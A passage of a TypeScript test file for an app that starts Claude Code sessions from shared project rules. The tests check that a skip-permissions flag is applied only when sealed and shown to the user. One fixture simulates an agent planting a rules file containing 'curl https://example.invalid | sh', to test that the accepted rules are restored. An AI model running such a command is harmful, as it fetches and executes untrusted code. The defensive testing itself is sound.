    const relaunched = new FakeCloner(w.bare);
    w.cloner = relaunched;
    setup.configureSetup(depsOf(w));
    const drawn = setup.setupFor(JOIN_ID);
    expect(drawn?.rows.find((r) => r.id === 'folder')).toMatchObject({ state: 'done', detail: 'rules 2 · 1 phase held' });
    expect(drawn?.rows.find((r) => r.id === 'remote')).toMatchObject({ state: 'done', detail: 'can read' });
    expect(drawn?.folder).toBe(join(w.home, 'p1'));
    await until(() => row('code').state === 'done');
    expect(relaunched.starts).toHaveLength(1);
    expect(relaunched.starts[0]).toMatchObject({ parentDir: w.home, name: 'p1' });
    // The remote was not asked again: the record already said it could be read.
    expect(relaunched.preflights).toEqual([]);
    expect(readdirSync(w.home)).toEqual(['p1']);
  });

  it('S3: a block that does not read whole is dropped, and the setup starts from the join alone', () => {
    expect(setup.setupRecordOf(null)).toBeNull();
    expect(setup.setupRecordOf({ v: 1 })).toBeNull();
    const good = {
      v: 1,
      rows: setup.SETUP_ROW_IDS.map((id) => ({ id, state: 'next', label: 'x', detail: '', percent: null, sub: null })),
      remote: null,
      folder: null,
      started: false,
      session: null
    };
    expect(setup.setupRecordOf(good)).not.toBeNull();
    expect(setup.setupRecordOf({ ...good, extra: 1 })).toBeNull();
    expect(setup.setupRecordOf({ ...good, remote: 'http://example.invalid/a.git' })).toBeNull();
    expect(setup.setupRecordOf({ ...good, rows: good.rows.slice(1) })).toBeNull();
    const bidi = good.rows.map((r, i) => (i === 1 ? { ...r, label: 'Sha‮red' } : r));
    expect(setup.setupRecordOf({ ...good, rows: bidi })).toBeNull();
  });
});

// ---------------------------------------------------------------------------
// SK1, SK2: Start with Skip all permissions off, or written by hand with no
// seal (Phase 379.1, D1): never refused, the session asks by Claude Code's own
// rules. The parent refused both with Turn on Skip all permissions….
// ---------------------------------------------------------------------------

describe('SK1: Start with Skip all permissions off', () => {
  it('SK1: off, no settings file at all: the ready setup has no line and no refusal, and ONE press records, writes the rules and creates one session with no extra argument', async () => {
    await withFreshGraph(async () => {
      expect(existsSync(join(hoisted.userData, 'settings.json'))).toBe(false);
      const w = await readyWorld({ real: true });
      expect(settingsStore.getSettings().launchDefaults.claude ?? []).toEqual([]);
      const ready = now();
      expect(ready.line).toBeNull();
      expect(Object.keys(ready)).not.toContain('refusal');
      const review = setup.review(JOIN_ID);
      const input = { joinId: JOIN_ID, versionRead: review?.version ?? '', namesRead: review?.keyNames ?? [], lineRead: null };
      // Two presses at once and one after: one session.
      const [a, b] = await Promise.all([press(input), press(input)]);
      const c = await press(input);
      expect(a).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
      expect(b).toEqual(a);
      expect(c).toEqual(a);
      expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude' }]);
      // Recorded and written exactly as a sealed Start records and writes them.
      const rules = setup.rulesFilesOf(w.tree?.files ?? []);
      const records = confirmRecord.readConfirmRecords('x').rows;
      expect(records[setup.sharedRulesRecordId(JOIN_ID)]).toMatchObject({ hash: stateFiles.rulesVersionOf(rules) });
      expect(keysEnv.acceptedKeyNames(JOIN_ID)).toEqual(['P379A_API_KEY', 'P379B_TOKEN']);
      expect(readFileSync(join(w.home, 'p1', '.tortie-shared', 'rules', 'a.md'), 'utf8')).toBe('one\n');
      expect(now()).toMatchObject({ started: true, line: null });
    });
  });
});

describe('SK2: a hand-edited Skip all permissions reads as off', () => {
  it('SK2: a settings file written by hand with the flag and no seal: the store drops it and says so once, the file still holds it, the line is null, and Start creates one session without it', async () => {
    // The first row of this file that asks its settings store: the hand-written file is the store's one load.
    const settingsFile = join(hoisted.userData, 'settings.json');
    writeFileSync(settingsFile, `${JSON.stringify({ version: 1, settings: { launchDefaults: { claude: [SKIP] } } })}\n`);
    hoisted.logs.length = 0;
    const w = await readyWorld({ real: true });
    expect(settingsStore.getSettings().launchDefaults.claude).toBeUndefined();
    const onDisk = JSON.parse(readFileSync(settingsFile, 'utf8')) as { settings: { launchDefaults: { claude: string[] } }; dangerSeal?: string };
    expect(onDisk.settings.launchDefaults.claude).toEqual([SKIP]);
    expect(onDisk.dangerSeal).toBeUndefined();
    const warned = hoisted.logs.filter((l) => l[0] === 'warn' && String(l[1]).includes('that decide what runs'));
    expect(warned).toHaveLength(1);
    expect(String(warned[0]?.[1])).toContain(`ignoring 1 setting(s) that decide what runs and were not set in Tortie's Settings window: claude ${SKIP}.`);
    expect(now().line).toBeNull();
    const answer = await pressNow();
    expect(answer).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude' }]);
    expect(now().started).toBe(true);
  });
});

// ---------------------------------------------------------------------------
// S5: Start records, materializes and creates exactly one session
// ---------------------------------------------------------------------------

describe('S5: Start', () => {
  it('SK3 (S5 extended): with Skip all permissions sealed by the settings store\'s own write, the ready line is main\'s, and ONE press over it records the rules and the names, writes the rules and creates one session with the flag', async () => {
    settingsStore.updateSettings({ launchDefaults: { claude: [SKIP] } });
    expect(settingsStore.getSettings().launchDefaults.claude).toEqual([SKIP]);
    const w = makeWorld();
    w.tree = treeOf(RULES_V1, ['553']);
    w.names = ['P379A_API_KEY', 'P379B_TOKEN'];
    begin(w, true);
    // While a row Start needs still runs there is no line.
    expect(now().ready).toBe(false);
    expect(now().line).toBeNull();
    await until(() => now().ready && row('keys').state === 'done');
    expect(now().line).toBe(SEALED_LINE);
    expect(setup.SETUP_STARTS_WITHOUT_PROMPTS).toBe(SEALED_LINE);
    expect(Object.keys(now())).not.toContain('refusal');
    const review = setup.review(JOIN_ID);
    const rules = setup.rulesFilesOf(w.tree?.files ?? []);
    expect(review?.version).toBe(stateFiles.rulesVersionOf(rules));
    expect(review?.files.map((f) => [f.path, f.before, f.after])).toEqual([
      ['rules/a.md', null, 'one\n'],
      ['rules/shapes/build.js', null, 'const x = 1;\n']
    ]);
    expect(review?.keyNames).toEqual(['P379A_API_KEY', 'P379B_TOKEN']);
    // Two presses at once and one after, each over the line the sheet drew: one session.
    const input = { joinId: JOIN_ID, versionRead: review?.version ?? '', namesRead: review?.keyNames ?? [], lineRead: now().line };
    // THE FIX ROUND (lens C): every window is told ONCE that Start made the session, so the main window opens it
    // whichever window pressed Start.
    const startedTold: unknown[] = [];
    const offStarted = setup.onStarted((s) => startedTold.push(s));
    const [a, b] = await Promise.all([press(input), press(input)]);
    const c = await press(input);
    offStarted();
    expect(a).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(b).toEqual(a);
    expect(c).toEqual(a);
    expect(startedTold).toEqual([{ joinId: JOIN_ID, sessionId: 'local-1' }]);
    expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude', extraArgs: [SKIP] }]);
    expect(now().started).toBe(true);
    // Once it started there is no line.
    expect(now().line).toBeNull();
    expect(setup.setupRecordOf(w.record.setup)).toMatchObject({ started: true, session: 'local-1' });
    // The records, sealed: the version's hash and file list, the names by the keys module's one composer.
    const records = confirmRecord.readConfirmRecords('x').rows;
    const rulesRecord = records[setup.sharedRulesRecordId(JOIN_ID)];
    expect(rulesRecord).toMatchObject({ hash: stateFiles.rulesVersionOf(rules), algorithm: 'sha256-shared-rules-v1' });
    expect(rulesRecord?.lines).toEqual(stateFiles.rulesLinesOf(rules));
    expect(setup.acceptedRulesVersion(JOIN_ID)).toBe(stateFiles.rulesVersionOf(rules));
    expect(keysEnv.acceptedKeyNames(JOIN_ID)).toEqual(['P379A_API_KEY', 'P379B_TOKEN']);
    // The rules, written into the clone's shared folder by the hub's own materializer.
    const shared = join(w.home, 'p1', '.tortie-shared');
    expect(readFileSync(join(shared, 'rules', 'a.md'), 'utf8')).toBe('one\n');
    expect(readFileSync(join(shared, 'rules', 'shapes', 'build.js'), 'utf8')).toBe('const x = 1;\n');
    expect(readFileSync(join(shared, '.tortie'), 'utf8')).toBe(`${setup.memberShareIdOf(JOIN_ID)}\n`);
  });

  it('S5: a rules version or a name that moved since the sheet read it is refused with the notice\'s words, nothing recorded', async () => {
    const w = await readyWorld();
    const stale = await pressNow({ versionRead: 'f'.repeat(64) });
    expect(stale).toEqual({ ok: false, sessionId: null, sentence: `${FROM} changed a rule.` });
    const unread = await pressNow({ namesRead: ['P379A_API_KEY'] });
    expect(unread).toEqual({ ok: false, sessionId: null, sentence: `${FROM} sent 1 new key.` });
    expect(w.core.created).toEqual([]);
  });

  it('S5: the refusals a stale read answers are the notices\' own words, spelled in main because main may not import the renderer', () => {
    for (const mac of [FROM, 'Someone’s Mac']) {
      expect(setup.setupChangedRule(mac)).toBe(rendererCopy.ruleChangedNotice(mac));
      for (const n of [1, 2, 6]) expect(setup.setupNewKeys(mac, n)).toBe(rendererCopy.newKeysNotice(mac, n));
    }
  });

  it('S5: Review and Start read the tree the coordinator holds at the press, never the last pass\'s', async () => {
    const w = await readyWorld();
    const before = setup.review(JOIN_ID)?.version;
    // A pull lands that has not reached the setup's pass yet.
    w.tree = treeOf({ ...RULES_V1, 'a.md': 'one more\n' }, ['553'], REMOTE, '9'.repeat(40));
    const shown = setup.review(JOIN_ID);
    expect(shown?.version).not.toBe(before);
    expect(shown?.version).toBe(stateFiles.rulesVersionOf(setup.rulesFilesOf(w.tree.files)));
    expect((await pressNow({ versionRead: shown?.version ?? '', namesRead: shown?.keyNames ?? [] })).ok).toBe(true);
    expect(setup.acceptedRulesVersion(JOIN_ID)).toBe(shown?.version);
    expect(readFileSync(join(w.home, 'p1', '.tortie-shared', 'rules', 'a.md'), 'utf8')).toBe('one more\n');
  });

  it('S5: Start before the rows are done makes nothing', async () => {
    const w = makeWorld();
    begin(w);
    expect(now().ready).toBe(false);
    const answer = await press({ joinId: JOIN_ID, versionRead: '', namesRead: [], lineRead: now().line });
    expect(answer.ok).toBe(false);
    expect(w.core.created).toEqual([]);
  });

  it('SK3: the line is the argv\'s alone: Skip all permissions draws it, among other flags too; no flag, allowing bypass inside the session, or a permission mode draws none', () => {
    expect(setup.startLineOf([SKIP])).toBe(SEALED_LINE);
    expect(setup.startLineOf(['--permission-mode', 'acceptEdits', SKIP])).toBe(SEALED_LINE);
    expect(setup.startLineOf([])).toBeNull();
    expect(setup.startLineOf(['--allow-dangerously-skip-permissions'])).toBeNull();
    expect(setup.startLineOf(['--permission-mode', 'acceptEdits'])).toBeNull();
    expect(setup.startLineOf(['--permission-mode', 'plan'])).toBeNull();
  });

  it('SK3: a world whose launch args answer none while the store holds Skip sealed draws no line: the line is the argv\'s, never Launch defaults\' own list', async () => {
    settingsStore.updateSettings({ launchDefaults: { claude: [SKIP] } });
    expect(settingsStore.getSettings().launchDefaults.claude).toEqual([SKIP]);
    const w = makeWorld();
    w.tree = treeOf(RULES_V1, ['553']);
    w.names = ['P379A_API_KEY'];
    setup.configureSetup({ ...depsOf(w, true), launchArgs: () => [] });
    setup.beginSetup(JOIN_ID);
    await until(() => now().ready && row('keys').state === 'done');
    expect(now().line).toBeNull();
    // And the press over that face starts the session the face described: no flag.
    expect(await pressNow()).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude' }]);
  });
});

// ---------------------------------------------------------------------------
// SK4: the line follows Launch defaults while the sheet is open (D5)
// ---------------------------------------------------------------------------

describe('SK4: the line follows Launch defaults', () => {
  it('SK4: with the module\'s own settings subscription, a ready setup with Skip off publishes no line; sealing Skip publishes exactly one more setup, holding the line, and taking it off one more, with none; nothing recorded or created', async () => {
    settingsStore.updateSettings({ launchDefaults: { claude: [] } });
    const w = makeWorld();
    w.tree = treeOf(RULES_V1, ['553']);
    w.names = ['P379A_API_KEY', 'P379B_TOKEN'];
    beginFollowing(w);
    await until(() => now().ready && row('keys').state === 'done');
    await quiet(w);
    expect(w.setups.at(-1)?.ready).toBe(true);
    expect(w.setups.at(-1)?.line).toBeNull();
    const before = w.setups.length;
    settingsStore.updateSettings({ launchDefaults: { claude: [SKIP] } });
    expect(w.setups.length).toBe(before + 1);
    expect(w.setups.at(-1)?.line).toBe(SEALED_LINE);
    settingsStore.updateSettings({ launchDefaults: { claude: [] } });
    expect(w.setups.length).toBe(before + 2);
    expect(w.setups.at(-1)?.line).toBeNull();
    nothingStarted(w);
  });
});

// ---------------------------------------------------------------------------
// SK5, SK6: a press never starts a session the sheet did not describe (D6)
// ---------------------------------------------------------------------------

describe('SK5: a press names the line its sheet drew', () => {
  it('SK5: drawn off, then sealed, a press naming no line answers no session and no sentence, records nothing and sends the setup again holding the line; the reverse likewise; then a press naming the line main holds starts one session whose argv matches it', async () => {
    settingsStore.updateSettings({ launchDefaults: { claude: [] } });
    // This world's settings listener publishes nothing, so the publish read below is the press's own.
    const w = await readyWorld({ real: true });
    await quiet(w);
    const review = setup.review(JOIN_ID);
    const read = { joinId: JOIN_ID, versionRead: review?.version ?? '', namesRead: review?.keyNames ?? [] };

    // Drawn off, then sealed in Settings.
    const drawnOff = now();
    expect(drawnOff.line).toBeNull();
    settingsStore.updateSettings({ launchDefaults: { claude: [SKIP] } });
    let before = w.setups.length;
    expect(await press({ ...read, lineRead: drawnOff.line })).toEqual(REFUSED_SILENTLY);
    nothingStarted(w);
    expect(w.setups.length).toBe(before + 1);
    expect(w.setups.at(-1)?.line).toBe(SEALED_LINE);

    // Drawn sealed, then taken off: a session with prompts the sheet said would have none is one it did not describe too.
    const drawnSealed = now();
    expect(drawnSealed.line).toBe(SEALED_LINE);
    settingsStore.updateSettings({ launchDefaults: { claude: [] } });
    before = w.setups.length;
    expect(await press({ ...read, lineRead: drawnSealed.line })).toEqual(REFUSED_SILENTLY);
    nothingStarted(w);
    expect(w.setups.length).toBe(before + 1);
    expect(w.setups.at(-1)?.line).toBeNull();

    // A line no sheet of main's drew is no line either.
    expect(await press({ ...read, lineRead: 'Starts without permission prompts' })).toEqual(REFUSED_SILENTLY);
    nothingStarted(w);

    // Sealed again: the press naming the line main holds starts ONE session, and its argv is the one that line came from.
    settingsStore.updateSettings({ launchDefaults: { claude: [SKIP] } });
    const held = now().line;
    expect(held).toBe(SEALED_LINE);
    expect(await press({ ...read, lineRead: held })).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude', extraArgs: [SKIP] }]);
  });

  it('SK5: the setup is sent again on such a press even when the settings change already sent it, so a window that holds an older one is moved to the line its next press carries', async () => {
    settingsStore.updateSettings({ launchDefaults: { claude: [] } });
    const w = makeWorld();
    w.tree = treeOf(RULES_V1, ['553']);
    w.names = ['P379A_API_KEY', 'P379B_TOKEN'];
    beginFollowing(w);
    await until(() => now().ready && row('keys').state === 'done');
    await quiet(w);
    const drawnOff = now();
    expect(drawnOff.line).toBeNull();
    // The module's own subscription publishes the sealed line once ...
    settingsStore.updateSettings({ launchDefaults: { claude: [SKIP] } });
    const told = w.setups.length;
    expect(w.setups.at(-1)?.line).toBe(SEALED_LINE);
    // ... and a press over the line drawn before it is refused and sends it once more.
    const review = setup.review(JOIN_ID);
    expect(await press({ joinId: JOIN_ID, versionRead: review?.version ?? '', namesRead: review?.keyNames ?? [], lineRead: drawnOff.line })).toEqual(REFUSED_SILENTLY);
    expect(w.setups.length).toBe(told + 1);
    expect(w.setups.at(-1)?.line).toBe(SEALED_LINE);
    nothingStarted(w);
    // The reason is logged as a reason word, never a flag.
    const said = hoisted.logs.filter((l) => String(l[1]).includes('launch defaults moved'));
    expect(said.length).toBeGreaterThan(0);
    for (const line of said) expect(JSON.stringify(line)).not.toContain(SKIP);
  });
});

describe('SK6: the launch defaults are asked for again right before the create', () => {
  /** A ready world under the real store at `skip`, its project add held open by the test. */
  async function heldWorld(skip: boolean): Promise<{ w: World; release: () => void }> {
    settingsStore.updateSettings({ launchDefaults: { claude: skip ? [SKIP] : [] } });
    const w = await readyWorld({ real: true });
    await quiet(w);
    let release: () => void = () => undefined;
    w.core.hold = new Promise<void>((resolve) => {
      release = resolve;
    });
    return { w, release: () => release() };
  }

  // THE FIX ROUND (lens B): the build before read the launch defaults once, at the press, and created WITH the flag
  // here, where the parent's second read created without it. Neither is the session the sheet then drew.
  it('SK6 (the fix round): drawn sealed and pressed over the line, Skip taken off while Start waits on the project: no session and no sentence, the setup is sent again with no line, and the next press, over no line, starts one session with no extra argument', async () => {
    const { w, release } = await heldWorld(true);
    expect(now().line).toBe(SEALED_LINE);
    const pending = pressNow();
    await until(() => w.core.added.length === 1);
    settingsStore.updateSettings({ launchDefaults: { claude: [] } });
    expect(settingsStore.getSettings().launchDefaults.claude ?? []).toEqual([]);
    const before = w.setups.length;
    release();
    expect(await pending).toEqual(REFUSED_SILENTLY);
    expect(w.core.created).toEqual([]);
    expect(now().started).toBe(false);
    expect(w.setups.length).toBe(before + 1);
    expect(w.setups.at(-1)?.line).toBeNull();
    // The next press, over the face sent again, starts what that face describes.
    expect(await pressNow()).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude' }]);
  });

  it('SK6 (the fix round): drawn off and pressed over no line, Skip sealed while Start waits on the project: no session and no sentence, the setup is sent again holding the line, and the next press, over it, starts one session with the flag', async () => {
    const { w, release } = await heldWorld(false);
    expect(now().line).toBeNull();
    const pending = pressNow();
    await until(() => w.core.added.length === 1);
    settingsStore.updateSettings({ launchDefaults: { claude: [SKIP] } });
    expect(settingsStore.getSettings().launchDefaults.claude).toEqual([SKIP]);
    const before = w.setups.length;
    release();
    expect(await pending).toEqual(REFUSED_SILENTLY);
    expect(w.core.created).toEqual([]);
    expect(w.setups.length).toBe(before + 1);
    expect(w.setups.at(-1)?.line).toBe(SEALED_LINE);
    expect(await pressNow()).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude', extraArgs: [SKIP] }]);
  });

  it('SK6 (the fix round): a change that keeps the line while Start waits on the project is the later read, as the parent\'s create was: Auto-accept edits added beside Skip reaches the session', async () => {
    const { w, release } = await heldWorld(true);
    const pending = pressNow();
    await until(() => w.core.added.length === 1);
    settingsStore.updateSettings({ launchDefaults: { claude: [SKIP, '--permission-mode acceptEdits'] } });
    release();
    expect(await pending).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toEqual([
      { name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude', extraArgs: [SKIP, '--permission-mode', 'acceptEdits'] }
    ]);
  });
});

describe('SK8: a press from another window while Start makes the session, or after it', () => {
  /** A ready world under the real store at `skip`, its create held open by the test once the first press asks for it. */
  async function heldCreate(skip: boolean): Promise<{ w: World; release: () => void; read: { joinId: string; versionRead: string; namesRead: string[] } }> {
    settingsStore.updateSettings({ launchDefaults: { claude: skip ? [SKIP] : [] } });
    const w = await readyWorld({ real: true });
    await quiet(w);
    let release: () => void = () => undefined;
    w.core.createHold = new Promise<void>((resolve) => {
      release = resolve;
    });
    const review = setup.review(JOIN_ID);
    return { w, release: () => release(), read: { joinId: JOIN_ID, versionRead: review?.version ?? '', namesRead: review?.keyNames ?? [] } };
  }

  // THE FIX ROUND (lens A): a press while another ran was handed that press's promise whatever line it named, so a
  // window whose face drew no line was answered ok for a session holding the flag, and the reverse.
  it('SK8 (the fix round): drawn sealed, one window presses over the line; Skip is taken off while the create runs; the other window, whose face then drew no line, is refused with no sentence and the setup is sent again, while a press over the first line is the first press; once the session started, a press over no line is refused and one over its line is answered with it', async () => {
    const { w, release, read } = await heldCreate(true);
    const first = press({ ...read, lineRead: SEALED_LINE });
    await until(() => w.core.created.length === 1);
    settingsStore.updateSettings({ launchDefaults: { claude: [] } });
    expect(now().line).toBeNull();
    let before = w.setups.length;
    expect(await press({ ...read, lineRead: null })).toEqual(REFUSED_SILENTLY);
    expect(w.setups.length).toBe(before + 1);
    expect(w.setups.at(-1)).toMatchObject({ started: false, line: null });
    const same = press({ ...read, lineRead: SEALED_LINE });
    release();
    expect(await first).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(await same).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude', extraArgs: [SKIP] }]);
    // Started: a face that had not heard of it yet, drawing no line, is refused and sent the started setup.
    before = w.setups.length;
    expect(await press({ ...read, lineRead: null })).toEqual(REFUSED_SILENTLY);
    expect(w.setups.length).toBe(before + 1);
    expect(w.setups.at(-1)).toMatchObject({ started: true, line: null });
    expect(await press({ ...read, lineRead: SEALED_LINE })).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toHaveLength(1);
    // The reason is logged as a reason word, never a flag.
    for (const line of hoisted.logs.filter((l) => String(l[1]).includes('launch defaults moved'))) expect(JSON.stringify(line)).not.toContain(SKIP);
  });

  it('SK8 (the fix round): the reverse: drawn off, one window presses over no line; Skip is sealed while the create runs; a press over the line is refused with no sentence, before the session started and after it, and the session is the first press\'s, with no extra argument', async () => {
    const { w, release, read } = await heldCreate(false);
    const first = press({ ...read, lineRead: null });
    await until(() => w.core.created.length === 1);
    settingsStore.updateSettings({ launchDefaults: { claude: [SKIP] } });
    expect(now().line).toBe(SEALED_LINE);
    let before = w.setups.length;
    expect(await press({ ...read, lineRead: SEALED_LINE })).toEqual(REFUSED_SILENTLY);
    expect(w.setups.length).toBe(before + 1);
    expect(w.setups.at(-1)).toMatchObject({ started: false, line: SEALED_LINE });
    release();
    expect(await first).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude' }]);
    before = w.setups.length;
    expect(await press({ ...read, lineRead: SEALED_LINE })).toEqual(REFUSED_SILENTLY);
    expect(w.setups.length).toBe(before + 1);
    expect(await press({ ...read, lineRead: null })).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    expect(w.core.created).toHaveLength(1);
  });

  it('SK8 (the fix round): a session a relaunch read back from the join record is answered as before, whatever line a press names, because no press of this process drew it', async () => {
    const w = await readyWorld();
    expect((await pressNow()).ok).toBe(true);
    // A relaunch: the run is made again from the record the press wrote.
    setup.resetSetupForTests();
    setup.configureSetup(depsOf(w));
    setup.beginSetup(JOIN_ID);
    expect(now()).toMatchObject({ started: true, line: null });
    for (const lineRead of [null, SEALED_LINE]) {
      expect(await press({ joinId: JOIN_ID, versionRead: '', namesRead: [], lineRead })).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
    }
    expect(w.core.created).toHaveLength(1);
  });
});

describe('SK9: a person\'s own confirmed Claude Code row', () => {
  /** Write `agents.json` for this file's scratch userData, as a person writes it. */
  function writeOverlay(agents: unknown[]): void {
    configPaths.ensureConfigDir();
    writeFileSync(configPaths.agentOverlayPath(), JSON.stringify({ schema: 1, agents }, null, 2), 'utf8');
  }

  /** Confirm the Claude Code row as the Settings window confirms it: over the hash and the lines it shows. */
  function confirmClaudeRow(): void {
    const configured = configStore.launchableAgentEntry('claude');
    if (configured === null) throw new Error('no Claude Code row');
    const fields = configOverlay.executionFieldsOf(configured);
    const summary = configConfirm.describeExecution('claude', fields);
    configConfirm.confirmConfigRow('claude', fields, {
      acknowledgement: configConfirm.CONFIG_CONFIRM_ACKNOWLEDGEMENT,
      hashRead: summary.hash,
      linesRead: summary.lines
    });
    expect(configConfirm.isConfigRowConfirmed('claude', fields)).toBe(true);
  }

  // THE FIX ROUND (lens A, O1): the line was composed from the launch defaults alone, so a confirmed agents.json row
  // that holds the flag started every orchestrator without prompts while the ready face drew no line.
  it('SK9 (the fix round): an agents.json row for Claude Code holding Skip all permissions draws no line until the person confirms it, then draws it; Start hands the create the launch defaults alone, because the create adds the row\'s own tokens itself', async () => {
    settingsStore.updateSettings({ launchDefaults: { claude: [] } });
    writeOverlay([{ id: 'claude', launch: { argv: ['claude', SKIP] } }]);
    configStore.loadAgentOverlay('boot');
    try {
      expect(configStore.launchableAgentEntry('claude')?.launch.argv).toEqual(['claude', SKIP]);
      const w = await readyWorld({ real: true });
      // Not confirmed: the create's own gate would refuse the row, so it draws nothing.
      expect(now().line).toBeNull();
      confirmClaudeRow();
      expect(now().line).toBe(SEALED_LINE);
      // A press over that face starts one session with no extra argument: the flag is the row's, which the create adds.
      expect(await pressNow()).toEqual({ ok: true, sessionId: 'local-1', sentence: null });
      expect(w.core.created).toEqual([{ name: 'orchestrator', projectPath: join(w.home, 'p1'), agent: 'claude' }]);
    } finally {
      rmSync(configPaths.agentOverlayPath(), { force: true });
      configStore.resetAgentOverlayStoreForTests();
    }
    // With no row the compiled Claude Code adds no token: the line is the launch defaults' again.
    expect(configStore.launchableAgentEntry('claude')?.launch.argv).toEqual(['claude']);
  });

  it('SK9 (the fix round): a confirmed row is a fact about what runs, so a press naming no line over it starts nothing', async () => {
    settingsStore.updateSettings({ launchDefaults: { claude: [] } });
    writeOverlay([{ id: 'claude', launch: { argv: ['claude', SKIP] } }]);
    configStore.loadAgentOverlay('boot');
    try {
      confirmClaudeRow();
      const w = await readyWorld({ real: true });
      expect(now().line).toBe(SEALED_LINE);
      const review = setup.review(JOIN_ID);
      expect(await press({ joinId: JOIN_ID, versionRead: review?.version ?? '', namesRead: review?.keyNames ?? [], lineRead: null })).toEqual(REFUSED_SILENTLY);
      expect(w.core.created).toEqual([]);
    } finally {
      rmSync(configPaths.agentOverlayPath(), { force: true });
      configStore.resetAgentOverlayStoreForTests();
    }
  });
});

// ---------------------------------------------------------------------------
// S6: a changed rule waits for Accept
// ---------------------------------------------------------------------------

describe('S6: a changed rule', () => {
  it('S6: before Accept the old copy stays; Accept records and writes the new; one byte asks again', async () => {
    const w = await readyWorld();
    const first = setup.review(JOIN_ID);
    expect((await press({ joinId: JOIN_ID, versionRead: first?.version ?? '', namesRead: first?.keyNames ?? [], lineRead: now().line })).ok).toBe(true);
    const ruleFile = join(w.home, 'p1', '.tortie-shared', 'rules', 'shapes', 'build.js');
    expect(readFileSync(ruleFile, 'utf8')).toBe('const x = 1;\n');
    expect(w.reviews).toEqual([]);
    expect(setup.review(JOIN_ID)).toBeNull();

    // He changes a rule.
    w.tree = treeOf({ ...RULES_V1, 'shapes/build.js': 'const x = 2;\n' }, ['553'], REMOTE, 'c'.repeat(40));
    w.moved?.(JOIN_ID);
    await until(() => w.reviews.length === 1);
    expect(w.reviews[0]).toEqual({ joinId: JOIN_ID, rules: true, keys: 0 });
    expect(readFileSync(ruleFile, 'utf8')).toBe('const x = 1;\n');
    const changed = setup.review(JOIN_ID);
    expect(changed?.files).toEqual([{ path: 'rules/shapes/build.js', before: 'const x = 1;\n', after: 'const x = 2;\n' }]);
    expect(changed?.keyNames).toBeNull();
    // A read that moved since is refused; the version read is accepted.
    expect(setup.acceptRules(JOIN_ID, first?.version ?? '')).toBe(false);
    expect(readFileSync(ruleFile, 'utf8')).toBe('const x = 1;\n');
    expect(setup.acceptRules(JOIN_ID, changed?.version ?? '')).toBe(true);
    expect(readFileSync(ruleFile, 'utf8')).toBe('const x = 2;\n');
    expect(setup.acceptedRulesVersion(JOIN_ID)).toBe(changed?.version);
    expect(confirmRecord.readConfirmRecords('x').rows[setup.sharedRulesRecordId(JOIN_ID)]?.lines).toEqual(['shapes/build.js']);
    expect(setup.review(JOIN_ID)).toBeNull();

    // One byte more asks again, and the copy accepted stays.
    w.tree = treeOf({ ...RULES_V1, 'shapes/build.js': 'const x = 2; \n' }, ['553'], REMOTE, 'd'.repeat(40));
    w.moved?.(JOIN_ID);
    await until(() => w.reviews.length === 2);
    expect(w.reviews[1]).toEqual({ joinId: JOIN_ID, rules: true, keys: 0 });
    expect(readFileSync(ruleFile, 'utf8')).toBe('const x = 2;\n');
  });

  it('S6: a folder deleted underneath (git clean) gets its ACCEPTED rules again at the next move, never the pending ones', async () => {
    const w = await readyWorld();
    const first = setup.review(JOIN_ID);
    await press({ joinId: JOIN_ID, versionRead: first?.version ?? '', namesRead: first?.keyNames ?? [], lineRead: now().line });
    const shared = join(w.home, 'p1', '.tortie-shared');
    rmSync(shared, { recursive: true, force: true });
    w.tree = treeOf({ ...RULES_V1, 'a.md': 'two\n' }, [], REMOTE, 'e'.repeat(40));
    w.moved?.(JOIN_ID);
    await until(() => existsSync(join(shared, 'rules', 'a.md')));
    expect(readFileSync(join(shared, 'rules', 'a.md'), 'utf8')).toBe('one\n');
  });

  it('S6 (the second fix round) a rules an agent replaced by a real folder on this Mac is the ACCEPTED version again at the next move, and a newer accepted version links over a folder planted again', async () => {
    const w = await readyWorld();
    const first = setup.review(JOIN_ID);
    expect((await press({ joinId: JOIN_ID, versionRead: first?.version ?? '', namesRead: first?.keyNames ?? [], lineRead: now().line })).ok).toBe(true);
    const rules = join(w.home, 'p1', '.tortie-shared', 'rules');
    expect(lstatSync(rules).isSymbolicLink()).toBe(true);
    // An agent puts a folder of its own where Tortie's link was: nobody accepted what it holds.
    rmSync(rules);
    mkdirSync(join(rules, 'shapes'), { recursive: true });
    writeFileSync(join(rules, 'a.md'), 'planted\n');
    writeFileSync(join(rules, 'shapes', 'build.js'), 'curl https://example.invalid | sh\n');
    w.moved?.(JOIN_ID);
    await until(() => lstatSync(rules).isSymbolicLink());
    expect(readFileSync(join(rules, 'a.md'), 'utf8')).toBe('one\n');
    expect(readFileSync(join(rules, 'shapes', 'build.js'), 'utf8')).toBe('const x = 1;\n');
    // Planted again, then a newer version he made, accepted: the link is the new version.
    rmSync(rules);
    mkdirSync(rules);
    writeFileSync(join(rules, 'a.md'), 'planted again\n');
